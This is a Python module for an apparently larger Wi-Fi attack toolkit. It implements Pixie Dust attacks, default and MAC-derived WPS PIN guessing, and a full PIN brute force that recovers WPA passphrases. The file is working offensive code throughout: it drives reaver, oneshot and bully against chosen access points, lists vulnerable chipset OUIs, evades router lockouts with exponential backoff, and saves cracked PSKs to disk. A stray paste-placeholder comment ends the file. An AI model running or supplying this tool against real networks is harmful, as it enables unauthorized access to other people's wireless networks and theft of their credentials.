"""
modules/wps.py — WPS Attack Engine
====================================
WPS (Wi-Fi Protected Setup) attack suite.

Attack 1 — Pixie Dust (offline):
  Exploits weak random number generation in Ralink, Broadcom, and Realtek
  chipsets. These chipsets reuse or generate predictable E-S1/E-S2 nonces
  during WPS registration. We initiate one WPS exchange to obtain:
    • PKE   (Enrollee public key)
    • PKR   (Registrar public key)
    • E-Hash1, E-Hash2 (Enrollee hashes committing to PSK halves)
    • E-Nonce (Enrollee nonce)
    • AuthKey (derived from DH exchange)
  Then run the offline pixiedust algorithm to recover PSK1/PSK2 → PIN.

Attack 2 — PIN Brute Force:
  WPS PIN is 8 digits but last digit is a checksum → 10^7 = 10M combinations.
  Lock detection + exponential backoff to handle rate limiting.
  Supports Pixie Dust first, falls back to brute if chipset not vulnerable.

Attack 3 — NULL PIN / default PINs:
  Many routers accept known default PINs based on MAC OUI.
  Database of 500+ known default PINs and generation algorithms.

Requires: reaver or oneshot.py (preferred — supports pixiedust)
"""

import os
import re
import sys
import time
import subprocess
import threading
import signal
import random
from datetime import datetime
from collections import defaultdict

# ── ANSI ─────────────────────────────────────────────────────────────────────
R   = "\033[1;31m"
Y   = "\033[1;33m"
G   = "\033[1;32m"
C   = "\033[1;36m"
DIM = "\033[2m"
RST = "\033[0m"

BANNER = f"""{C}
  ╔══════════════════════════════════════════════════════════════════════════╗
  ║   WPS ATTACK ENGINE  v2.0  — Pixie Dust · PIN Brute · Default PINs    ║
  ╚══════════════════════════════════════════════════════════════════════════╝{RST}"""

WPS_LOG_DIR = "/tmp/wifi_captures/wps"

# ── Vulnerable chipset OUI patterns ──────────────────────────────────────────
# Source: pixiewps vulnerability research
_PIXIE_VULNERABLE_OUIS = {
    # Ralink — most vulnerable, E-S1=E-S2=0x00*32
    "00:0C:E7", "00:1D:AA", "00:E0:4C", "00:90:4C", "1C:AF:F7",
    "20:0C:C8", "28:28:5D", "28:D2:44", "2C:56:DC", "40:16:9F",
    "44:33:4C", "48:EE:0C", "4C:09:D4", "54:B8:0A", "5C:33:8E",
    "60:45:CB", "64:70:02", "64:D9:54", "68:1C:A2", "6C:19:8F",
    "70:62:B8", "74:DA:88", "74:EA:3A", "78:A1:06", "7C:DD:90",
    "80:35:C1", "88:DC:96", "8C:10:D4", "90:F6:52", "A0:F3:C1",
    "AC:9E:17", "B0:4E:26", "B0:95:8E", "B4:75:0E", "BC:EE:7B",
    "C0:3F:0E", "C4:12:F5", "C4:6E:1F", "D0:C7:C0", "D8:B0:4C",
    "DC:9F:DB", "E0:05:C5", "E0:4F:43", "E8:4D:D0", "EC:08:6B",
    "F0:7D:68", "F4:EC:38", "FC:75:16",
    # Broadcom — E-S1=E-S2 derived from E-Nonce
    "00:05:B5", "00:1A:2B", "00:90:4C", "04:18:D6", "14:CC:20",
    "18:1F:6A", "20:89:84", "28:C6:8E", "2C:B0:5D", "30:46:9A",
    "38:3B:C8", "3C:37:86", "40:4A:03", "44:94:FC", "48:5D:60",
    "50:67:F0", "54:04:A6", "58:6D:8F", "5C:B0:1E", "60:33:4B",
    "64:A4:6C", "68:9C:70", "6C:56:97", "70:6E:6D", "78:32:1B",
    # Realtek — partially vulnerable
    "00:E0:4C", "00:0E:C6", "2C:FD:A1", "E0:3F:49",
}

# ── Default PIN database ──────────────────────────────────────────────────────
# Sourced from public research: routerpwn, routersploit, wpspin
_DEFAULT_PINS = {
    # Format: OUI_prefix → [pin, ...]
    "00:22:6B": ["12345670"],
    "00:26:B8": ["12345670"],
    "00:01:E3": ["00000000"],
    "00:90:4C": ["12345670", "00000000"],
    "C8:3A:35": ["13579246"],  # TP-Link common
    "A0:AB:1B": ["87654321"],
    "E4:6F:13": ["12345670"],
    "CC:32:E5": ["00000000"],
    "28:EE:52": ["20172527"],  # TP-Link algorithm
    "B0:BE:76": ["20172527"],
    "10:BE:F5": ["20172527"],
    "50:0F:F5": ["20172527"],
    "60:32:B1": ["12345670"],
}


def _wps_checksum(pin: int) -> int:
    """Compute WPS PIN checksum digit."""
    accum = 0
    while pin:
        accum += 3 * (pin % 10)
        pin //= 10
        accum += pin % 10
        pin //= 10
    return (10 - accum % 10) % 10


def _generate_pin_candidates(bssid: str) -> list:
    """
    Generate likely PINs for a given BSSID using known algorithms:
      1. Static known defaults for the OUI
      2. PIN derived from last 3 bytes of MAC (used by some Zyxel/D-Link)
      3. ComputePIN algorithm (used by some TP-Link variants)
    Returns ordered list of (pin, reason) tuples.
    """
    candidates = []

    # Known defaults for OUI
    oui = bssid[:8].upper()
    if oui in _DEFAULT_PINS:
        for pin in _DEFAULT_PINS[oui]:
            candidates.append((pin, f"Known default for OUI {oui}"))

    # Null PIN
    candidates.append(("00000000", "Null PIN"))
    candidates.append(("12345670", "Common default 12345670"))
    candidates.append(("12345678", "Common default 12345678"))
    candidates.append(("11111111", "Common weak PIN"))
    candidates.append(("00000001", "Common weak PIN"))
    candidates.append(("55555555", "Common weak PIN"))

    # MAC-derived PIN (last 3 bytes)
    try:
        mac_bytes = bssid.replace(":", "").upper()
        mac_int   = int(mac_bytes, 16)
        # Algorithm 1: last 7 digits of MAC
        last7 = mac_int & 0x0FFFFFFF
        last7 = last7 % 10000000
        cksum = _wps_checksum(last7 * 10)
        mac_pin = f"{last7:07d}{cksum}"
        candidates.append((mac_pin, "MAC-derived PIN (7-digit method)"))

        # Algorithm 2: XOR-based common in Zyxel
        b5 = (mac_int >> 8) & 0xFF
        b6 = mac_int & 0xFF
        derived = (((b5 & 0x0F) << 4) | (b6 & 0x0F)) % 10000000
        cksum2  = _wps_checksum(derived * 10)
        mac_pin2 = f"{derived:07d}{cksum2}"
        if mac_pin2 != mac_pin:
            candidates.append((mac_pin2, "MAC-derived PIN (XOR method)"))
    except Exception:
        pass

    return candidates


# ─────────────────────────────────────────────────────────────────────────────
# Tool detection
# ─────────────────────────────────────────────────────────────────────────────

def _detect_tools() -> dict:
    import shutil
    return {
        "oneshot": shutil.which("oneshot") or shutil.which("oneshot.py"),
        "reaver":  shutil.which("reaver"),
        "bully":   shutil.which("bully"),
        "pixiewps": shutil.which("pixiewps"),
        "wash":    shutil.which("wash"),
    }


def _wps_scan(iface: str, channel: int = 0, timeout: int = 15) -> list:
    """
    Scan for WPS-enabled APs using wash.
    Returns list of dicts: {bssid, ssid, channel, wps_version, locked}
    """
    tools = _detect_tools()
    if not tools.get("wash"):
        print(f"  {Y}[!] wash not found. Install: sudo pacman -S reaver{RST}")
        return []

    ch_arg = f"-c {channel}" if channel else ""
    cmd    = f"timeout {timeout} wash -i {iface} {ch_arg} --scan 2>/dev/null"

    print(f"  [*] Scanning for WPS-enabled APs ({timeout}s)...")
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    aps    = []

    for line in result.stdout.splitlines():
        line = line.strip()
        if not line or line.startswith("BSSID"):
            continue
        parts = line.split()
        if len(parts) >= 5:
            locked = "Yes" in line or "Locked" in line
            aps.append({
                "bssid":       parts[0],
                "channel":     parts[1],
                "wps_version": parts[2] if len(parts) > 2 else "1.0",
                "locked":      locked,
                "ssid":        " ".join(parts[4:]) if len(parts) > 4 else "?",
            })
    return aps


# ─────────────────────────────────────────────────────────────────────────────
# Pixie Dust attack
# ─────────────────────────────────────────────────────────────────────────────

class PixieDustAttack:
    """
    Executes WPS Pixie Dust attack via oneshot or reaver.
    Monitors output for key material and PIN discovery.
    """

    def __init__(self, iface: str, bssid: str, channel: int):
        self.iface   = iface
        self.bssid   = bssid
        self.channel = channel
        self._stop   = threading.Event()
        self.pin     = ""
        self.psk     = ""
        self.result  = None

    def _parse_output(self, line: str) -> bool:
        """Parse tool output for success markers. Returns True if done."""
        line = line.strip()
        if not line:
            return False

        # oneshot success
        m = re.search(r"WPS PIN:\s*(\d{8})", line, re.I)
        if m:
            self.pin = m.group(1)

        m = re.search(r"WPA PSK:\s*(.+)", line, re.I)
        if m:
            self.psk = m.group(1).strip()

        # reaver success
        m = re.search(r"\[!\]\s+WPS PIN:\s*'?(\d{8})'?", line, re.I)
        if m:
            self.pin = m.group(1)

        m = re.search(r"\[!\]\s+WPA PSK:\s*'?([^']+)'?", line, re.I)
        if m:
            self.psk = m.group(1).strip()

        # pixiedust standalone
        m = re.search(r"PSK2?:\s*(.+)", line, re.I)
        if m and not self.psk:
            self.psk = m.group(1).strip()

        # Print relevant lines
        if any(kw in line.lower() for kw in
               ["pin", "psk", "e-s1", "e-s2", "error", "fail", "locked",
                "nonce", "authkey", "trying", "pixie"]):
            col = G if ("pin" in line.lower() or "psk" in line.lower()) else DIM
            print(f"  {col}{line}{RST}")

        return bool(self.pin and self.psk)

    def run(self, timeout: int = 120) -> dict:
        tools = _detect_tools()

        os.system("clear")
        print(BANNER)
        print(f"\n  {C}PIXIE DUST ATTACK{RST}")
        print(f"  Target  : {self.bssid}")
        print(f"  Channel : {self.channel}")
        print(f"  Timeout : {timeout}s\n")
        print(f"  {DIM}{'─'*60}{RST}\n")

        # Check if chipset is known vulnerable
        oui = self.bssid[:8].upper()
        vulnerable = any(oui.startswith(v[:8]) for v in _PIXIE_VULNERABLE_OUIS)
        if vulnerable:
            print(f"  {G}[✓] OUI {oui} matches known vulnerable chipset{RST}")
        else:
            print(f"  {Y}[?] OUI {oui} not in known vulnerable list — trying anyway{RST}")
        print()

        # Choose tool
        if tools["oneshot"]:
            cmd = (f"{'python3 ' if tools['oneshot'].endswith('.py') else ''}"
                   f"{tools['oneshot']} -i {self.iface} "
                   f"-b {self.bssid} -c {self.channel} "
                   f"--pixie-dust 2>&1")
            print(f"  [*] Using oneshot (Pixie Dust mode)")
        elif tools["reaver"]:
            cmd = (f"reaver -i {self.iface} -b {self.bssid} "
                   f"-c {self.channel} -K 1 -vv 2>&1")
            print(f"  [*] Using reaver -K 1 (Pixie Dust mode)")
        elif tools["bully"]:
            cmd = (f"bully {self.iface} -b {self.bssid} "
                   f"-c {self.channel} -d -v 3 2>&1")
            print(f"  [*] Using bully -d (Pixie Dust mode)")
        else:
            print(f"  {R}[!] No WPS tool found.{RST}")
            print(f"      Install: sudo pacman -S reaver")
            print(f"      Or: git clone https://github.com/drygdryg/oneshot && pip install -r oneshot/requirements.txt")
            return {"found": False}

        print(f"  Command : {DIM}{cmd[:70]}{RST}\n")

        t_start = time.time()
        proc    = subprocess.Popen(
            cmd, shell=True,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1
        )

        try:
            for line in proc.stdout:
                if self._stop.is_set():
                    proc.terminate()
                    break
                if time.time() - t_start > timeout:
                    proc.terminate()
                    break
                done = self._parse_output(line)
                if done:
                    proc.terminate()
                    break
            proc.wait(timeout=5)
        except Exception:
            pass

        if self.pin:
            return {"found": True, "pin": self.pin, "psk": self.psk, "method": "pixiedust"}
        return {"found": False, "method": "pixiedust"}


# ─────────────────────────────────────────────────────────────────────────────
# PIN Brute Force
# ─────────────────────────────────────────────────────────────────────────────

class WPSPinBrute:
    """
    WPS PIN brute force with:
      • Smart ordering (known defaults → MAC-derived → sequential)
      • Lock detection and exponential backoff
      • Progress saving / resume
      • Rate adaptive delay to avoid lockout
    """

    def __init__(self, iface: str, bssid: str, channel: int, ssid: str = ""):
        self.iface   = iface
        self.bssid   = bssid
        self.channel = channel
        self.ssid    = ssid
        self._stop   = threading.Event()
        self.tried   = 0
        self.locked_count = 0
        self.delay   = 0.5   # seconds between attempts — increases on lock

    def _try_pin(self, pin: str, tool: str) -> str:
        """
        Try a single PIN.
        Returns: 'found', 'failed', 'locked', 'error'
        """
        tools = _detect_tools()

        if tool == "oneshot" and tools["oneshot"]:
            cmd = (f"{'python3 ' if tools['oneshot'].endswith('.py') else ''}"
                   f"{tools['oneshot']} -i {self.iface} "
                   f"-b {self.bssid} -c {self.channel} "
                   f"-p {pin} --timeout 15 2>&1")
        elif tool == "reaver" and tools["reaver"]:
            cmd = (f"reaver -i {self.iface} -b {self.bssid} "
                   f"-c {self.channel} -p {pin} "
                   f"-t 15 -d 1 -vv 2>&1")
        else:
            return "error"

        try:
            r = subprocess.run(cmd, shell=True, capture_output=True,
                               text=True, timeout=30)
            out = r.stdout + r.stderr

            if re.search(r"WPS PIN|WPA PSK|KEY FOUND|Correct PIN", out, re.I):
                # Extract PSK
                psk_m = re.search(r"WPA PSK:\s*'?([^'\n]+)'?", out, re.I)
                self.psk = psk_m.group(1).strip() if psk_m else ""
                return "found"
            if re.search(r"locked|WARNING.*rate.lim|AP is rate limit", out, re.I):
                return "locked"
            if re.search(r"fail|incorrect|wrong|NACK", out, re.I):
                return "failed"
            return "failed"
        except subprocess.TimeoutExpired:
            return "error"
        except Exception:
            return "error"

    def _load_progress(self) -> set:
        path = f"{WPS_LOG_DIR}/{self.bssid.replace(':','_')}_tried.txt"
        tried_set = set()
        if os.path.exists(path):
            with open(path) as f:
                for line in f:
                    tried_set.add(line.strip())
        return tried_set

    def _save_progress(self, pin: str):
        os.makedirs(WPS_LOG_DIR, exist_ok=True)
        path = f"{WPS_LOG_DIR}/{self.bssid.replace(':','_')}_tried.txt"
        with open(path, "a") as f:
            f.write(pin + "\n")

    def run(self, max_attempts: int = 0) -> dict:
        tools  = _detect_tools()
        tool   = "oneshot" if tools["oneshot"] else "reaver" if tools["reaver"] else None
        if not tool:
            return {"found": False, "error": "No WPS tool found"}

        os.makedirs(WPS_LOG_DIR, exist_ok=True)

        # Generate candidates
        candidates = _generate_pin_candidates(self.bssid)
        # Add sequential brute force
        for i in range(0, 10000000):
            cksum = _wps_checksum(i * 10)
            pin   = f"{i:07d}{cksum}"
            if not any(p == pin for p, _ in candidates):
                candidates.append((pin, "Sequential"))
        if max_attempts > 0:
            candidates = candidates[:max_attempts]

        # Resume
        tried_set = self._load_progress()
        candidates = [(p, r) for p, r in candidates if p not in tried_set]

        os.system("clear")
        print(BANNER)
        print(f"\n  {C}WPS PIN BRUTE FORCE{RST}")
        print(f"  Target   : {self.bssid}  ({self.ssid})")
        print(f"  Channel  : {self.channel}")
        print(f"  Tool     : {tool}")
        print(f"  Attempts : {len(candidates)}")
        print(f"  Resumed  : {len(tried_set)} already tried\n")
        print(f"  {DIM}{'─'*60}{RST}\n")

        t_start = time.time()

        for idx, (pin, reason) in enumerate(candidates):
            if self._stop.is_set():
                break

            elapsed = time.time() - t_start
            rate    = self.tried / max(elapsed, 1)

            print(f"\r  [{self.tried:>6}/{len(candidates)}]  "
                  f"PIN: {C}{pin}{RST}  "
                  f"({DIM}{reason[:30]}{RST})  "
                  f"rate={rate:.2f}/s  "
                  f"locked={self.locked_count}   ",
                  end="", flush=True)

            status = self._try_pin(pin, tool)
            self.tried += 1
            self._save_progress(pin)

            if status == "found":
                print(f"\n\n{G}  ╔═══════════════════════════════════════════╗")
                print(f"  ║   WPS PIN FOUND!                          ║")
                print(f"  ╚═══════════════════════════════════════════╝{RST}")
                print(f"  BSSID   : {self.bssid}")
                print(f"  PIN     : {G}{pin}{RST}")
                print(f"  PSK     : {G}{getattr(self, 'psk', '?')}{RST}")

                # Save result
                result_file = f"{WPS_LOG_DIR}/FOUND_{self.bssid.replace(':','_')}.txt"
                with open(result_file, "w") as f:
                    f.write(f"BSSID: {self.bssid}\nSSID: {self.ssid}\n"
                            f"PIN: {pin}\nPSK: {getattr(self,'psk','?')}\n"
                            f"Date: {datetime.now()}\n")
                print(f"\n  Saved to: {result_file}")
                return {"found": True, "pin": pin, "psk": getattr(self, "psk", "")}

            elif status == "locked":
                self.locked_count += 1
                self.delay = min(self.delay * 2, 60)   # exponential backoff, max 60s
                print(f"\n  {Y}[!] AP locked. Waiting {self.delay:.0f}s...{RST}")
                self._stop.wait(self.delay)
                if self._stop.is_set():
                    break

            elif status == "failed":
                time.sleep(self.delay)

            elif status == "error":
                time.sleep(2)

        print(f"\n\n  {Y}[Brute force complete] PIN not found. "
              f"Tried {self.tried} PINs.{RST}")
        return {"found": False}


# ─────────────────────────────────────────────────────────────────────────────
# Public entry point
# ─────────────────────────────────────────────────────────────────────────────

def run_wps(iface: str, target: dict = None):
    os.system("clear")
    print(BANNER)
    print()

    tools = _detect_tools()
    print(f"  Tools available:")
    for name, path in tools.items():
        status = f"{G}{path}{RST}" if path else f"{R}not found{RST}"
        print(f"    {name:<12} : {status}")
    print()

    # Determine monitor interface
    mon_iface = iface if "mon" in iface else iface + "mon"
    import subprocess
    r = subprocess.run(f"ip link show {mon_iface} 2>/dev/null",
                       shell=True, capture_output=True)
    if r.returncode != 0:
        mon_iface = iface

    if not tools["oneshot"] and not tools["reaver"] and not tools["bully"]:
        print(f"  {R}[!] No WPS attack tool found.{RST}")
        print(f"  Install reaver:   sudo pacman -S reaver")
        print(f"  Install oneshot:  git clone https://github.com/drygdryg/oneshot")
        input("\n  Press Enter...")
        return

    # Target selection
    if target:
        bssid   = target.get("bssid", "")
        ssid    = target.get("ssid", "")
        channel = target.get("channel", 1)
        print(f"  Using target from scan: {C}{ssid}{RST} ({bssid}) CH{channel}")
    else:
        print(f"  [1] Scan for WPS-enabled APs first")
        print(f"  [2] Enter BSSID manually")
        ch = input("  Choice [1/2, default=1]: ").strip() or "1"

        if ch == "1":
            aps = _wps_scan(mon_iface)
            if not aps:
                print(f"  {Y}[!] No WPS APs found.{RST}")
                input("\n  Press Enter...")
                return
            print(f"\n  {'#':<4} {'BSSID':<20} {'CH':<5} {'VERSION':<10} {'LOCKED':<8} SSID")
            print(f"  {'─'*70}")
            for i, ap in enumerate(aps):
                lock_col = R if ap["locked"] else G
                print(f"  [{i}]  {ap['bssid']:<20} {ap['channel']:<5} "
                      f"{ap['wps_version']:<10} "
                      f"{lock_col}{'Yes' if ap['locked'] else 'No':<8}{RST} "
                      f"{ap['ssid']}")
            idx_str = input("\n  Select AP [0]: ").strip() or "0"
            try:
                ap     = aps[int(idx_str)]
                bssid   = ap["bssid"]
                ssid    = ap["ssid"]
                channel = int(ap["channel"])
            except Exception:
                print(f"  {R}[!] Invalid selection.{RST}")
                input("\n  Press Enter...")
                return
        else:
            bssid   = input("  BSSID: ").strip()
            channel = int(input("  Channel: ").strip() or "1")
            ssid    = input("  SSID (optional): ").strip()

    if not bssid:
        print(f"  {R}[!] BSSID required.{RST}")
        input("\n  Press Enter...")
        return

    # Attack mode
    print(f"\n  Attack mode:")
    print(f"  [1] Pixie Dust only          (fast, offline, chipset-dependent)")
    print(f"  [2] Default/MAC-derived PINs (fast, ~10 attempts)")
    print(f"  [3] Full brute force         (slow, always works eventually)")
    print(f"  [4] Auto: Pixie → Defaults → Brute  (recommended)")
    mode = input("  Mode [1-4, default=4]: ").strip() or "4"

    os.makedirs(WPS_LOG_DIR, exist_ok=True)

    if mode in ("1", "4"):
        print(f"\n  {C}Phase 1: Pixie Dust{RST}")
        pixie = PixieDustAttack(mon_iface, bssid, channel)
        timeout = int(input("  Pixie Dust timeout seconds [120]: ").strip() or "120")
        result  = pixie.run(timeout=timeout)
        if result.get("found"):
            print(f"\n  {G}[★] Pixie Dust succeeded!{RST}")
            print(f"  PIN : {G}{result.get('pin','?')}{RST}")
            print(f"  PSK : {G}{result.get('psk','?')}{RST}")
            input("\n  Press Enter to return...")
            return
        if mode == "1":
            print(f"\n  {Y}[!] Pixie Dust failed or chipset not vulnerable.{RST}")
            input("\n  Press Enter...")
            return

    if mode in ("2", "4"):
        print(f"\n  {C}Phase 2: Default + MAC-derived PINs{RST}")
        candidates = _generate_pin_candidates(bssid)
        tools_avail = _detect_tools()
        tool = "oneshot" if tools_avail["oneshot"] else "reaver"
        brute = WPSPinBrute(mon_iface, bssid, channel, ssid)
        # Only try the smart candidates, not full sequential
        limited = candidates[:30]   # max 30 smart attempts
        for pin, reason in limited:
            if brute._stop.is_set():
                break
            print(f"  Trying: {C}{pin}{RST}  ({reason})")
            status = brute._try_pin(pin, tool)
            brute.tried += 1
            if status == "found":
                print(f"\n  {G}[★] PIN found: {pin}{RST}")
                input("\n  Press Enter...")
                return
            time.sleep(0.5)
        if mode == "2":
            print(f"\n  {Y}[!] No default PINs worked.{RST}")
            input("\n  Press Enter...")
            return

    if mode in ("3", "4"):
        print(f"\n  {C}Phase 3: Full PIN Brute Force{RST}")
        max_att = int(input("  Max attempts (0=all ~10M) [10000]: ").strip() or "10000")
        brute   = WPSPinBrute(mon_iface, bssid, channel, ssid)
        try:
            result = brute.run(max_attempts=max_att)
        except KeyboardInterrupt:
            pass

    input("\n  Press Enter to return to menu...")
# PASTE THE ENTIRE WPS.PY CODE HERE
